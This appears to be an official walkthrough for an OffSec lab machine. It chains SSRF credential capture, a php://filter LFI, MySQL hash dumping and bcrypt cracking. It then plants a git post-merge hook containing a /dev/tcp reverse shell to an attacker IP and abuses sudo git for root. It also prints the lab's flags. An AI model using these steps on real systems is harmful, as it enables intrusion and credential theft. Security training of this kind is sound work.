# Production — Official Walkthrough

> **Platform:** OffSec Labs  
> **Level:** Intermediate  
> **Flags:** 2 | **XP:** 20  
> **Areas:** Web Application Penetration Testing, Password Cracking, Privilege Escalation, Version Control

---

## Recon

Starting with an nmap scan, we see SSH and port 5000 open.

```bash
nmap -sC -sV -vv 192.168.1.10
```

Checking the website on port 5000, we see nothing interesting. Running ffuf we can detect a login endpoint in `/login`

```bash
ffuf -u http://192.168.1.10:5000/FUZZ -w big.txt
```

```
forgot-password         [Status: 200, Size: 2524, Words: 611, Lines: 122, Duration: 165ms]
login                   [Status: 200, Size: 3164, Words: 754, Lines: 139, Duration: 116ms]
```

Visiting the page and testing some login and payloads, doesn't show anything, same goes for the forgot-password page.

---

## SSRF — Stealing Credentials

If we intercepted the request using BurpSuite or Caido, we will see the page sends a request like:

```
username=test&password=teset&authURL=http://127.0.0.1:8081
```

This looks like a server used for the authentication on the server, we can try redirecting the URL to our server to ourselves and test if it does authenticate internally too.

Using curl, let's send a request like:

```bash
curl -X POST http://192.168.1.10/login --data "username=test&password=teset&authURL=http://192.168.100.20:9000"
```

Before sending the request, we will open a netcat listener and then send it, we can see we captured a request:

```bash
nc -lnvp 9000
Listening on 0.0.0.0 9000
<SNIP>
Authorization: Basic YXV0aDpTdXBlclNlY3JldFBhNTV3MHJkIQ==
```

We see the server was doing HTTP basic auth, we can base64 decode this and get a username and password to SSH with.

```bash
echo "YXV0aDpTdXBlclNlY3JldFBhNTV3MHJkIQ==" | base64 -d ; echo
auth:SuperSecretPa55w0rd!
```

---

## SSH — Initial Access

We can SSH into the server and enumerating local ports, we see port 80 listening on 127.0.0.1

```bash
ss -natpl
```

```
LISTEN  0  511  127.0.0.1:80  0.0.0.0:*
```

So we need to do port forwarding:

```bash
sudo ssh -L 80:127.0.0.1:80 auth@192.168.1.10
```

Before browsing the file, let's see the root of this webserver and see the files and if we have read access, going into `/var/www/html` we see a couple of files like `config.php`, `login.php` etc… But we can NOT read them.

---

## LFI — Reading PHP Source

In the website's homepage we can reserve a meeting. Filling data, and it will redirect us to:

```
http://127.0.0.1/reserve.php?reservation=d41d8cd98f00b204e9800998ecf8427e.txt
```

We have a potential LFI here, but if we want to read the php code, we must use PHP filters, so lets do a payload of:

```
http://127.0.0.1/reserve.php?reservation=php://filter/convert.base64-encode/resource=config.php
```

We will get a huge base64 text, decoding it shows some credentials:

```php
<?php

$server = "localhost";
$DBUser = "productionDBUser";
$DBPassword = "productionDBPassword0!";
$DBName = "production";

try{
    $conn = mysqli_connect($server, $DBUser, $DBPassword, $DBName);
}

catch (mysqli_sql_exception $e) {
    echo "Could not connect" . $e->getMessage();
}
?>
```

---

## MySQL — Extracting Hashes

We have mysql credentials, we can use them and connect to the database and check if there are any credentials there.

```bash
mysql -u productionDBUser -pproductionDBPassword0!
```

```sql
mysql> show databases;
+--------------------+
| Database           |
+--------------------+
| production         |
| information_schema |
| performance_schema |
+--------------------+

mysql> use production;

mysql> show tables;
+-----------------------+
| Tables_in_production  |
+-----------------------+
| users                 |
+-----------------------+

mysql> select * from users;
+----------+--------------------------------------------------------------+
| username | password                                                     |
+----------+--------------------------------------------------------------+
| james    | $2a$12$xkBkekThPZCGr4HdQeTZWOVw9ii9WYM/MgD52V7sSXukjKj/7QPnO |
+----------+--------------------------------------------------------------+
```

---

## Cracking bcrypt Hash

We have a hash for the james user, but cracking it like usual won't do, we need to use rules which is really a common and helpful thing when cracking hashes.

```bash
hashcat -m 3200 -r /usr/share/hashcat/rules/best64.rule hash.txt /opt/rockyou.txt
```

After a bit, it will crack and showing us cleartext password **`thedecember`** and we can SSH using that user.

---

## Lateral Movement — james

Checking sudo rules, we see we can merge a repository as the `ava` user.

```bash
sudo -l
[sudo] password for james:
```

```
User james may run the following commands:
    (ava : ava) /usr/bin/git -C /opt/TestingRepo merge *
```

---

## Git Post-Merge Hook — Escalating to ava

Git repositories have a special thing called hooks, which is something to execute at certain point, one of them is `post-merge`, what we can do is we can create a new branch in this repository, add new data to it, plan a hook in `/opt/TestingRepo/.git/hooks/post-merge` and then run the sudo command, we will get command execution as `ava`. Here's how:

```bash
$ pwd
/opt/TestingRepo

$ git checkout -b hacked
Switched to a new branch 'hacked'

$ echo testing > newFile
$ git add newFile
$ git commit -m "hacked this"
[hacked a621bfa] hacked this
 1 file changed, 1 insertion(+)
 create mode 100644 newFile
```

Now add the following in the post-merge file:

```bash
$ cat .git/hooks/post-merge
sh -i >& /dev/tcp/192.168.1.20/9001 0>&1

$ chmod +x .git/hooks/post-merge
```

Switch back to master and trigger the merge as ava:

```bash
$ git checkout master
M       README.md
Switched to branch 'master'
Your branch is up to date with 'origin/master'.

$ sudo -u ava /usr/bin/git -C /opt/TestingRepo merge hacked
```

On another terminal, we have `nc -lnvp 9001` running and waiting for a connection, after we run the sudo command, we will see we got a call back, and now we are the `ava` user.

```bash
$ whoami
ava
```

And we read local.txt:

```
cat local.txt
bab5c50fa70837290973f3d1669e0dcf
```

---

## Sudo Git — Root

Now let's test what can the user `ava` do:

```bash
sudo -l
```

```
User ava may run the following commands:
    (ALL : ALL) NOPASSWD: /usr/bin/git
```

So basically we can do git as root, let's do:

```bash
sudo git branch --help config
```

Then let's do `!/bin/bash` and we get a root shell:

```bash
id
uid=0(root) gid=0(root) groups=0(root)
```

And we read proof.txt:

```
cat proof.txt
8b4524b69917fbef38ad893f1046049f
```
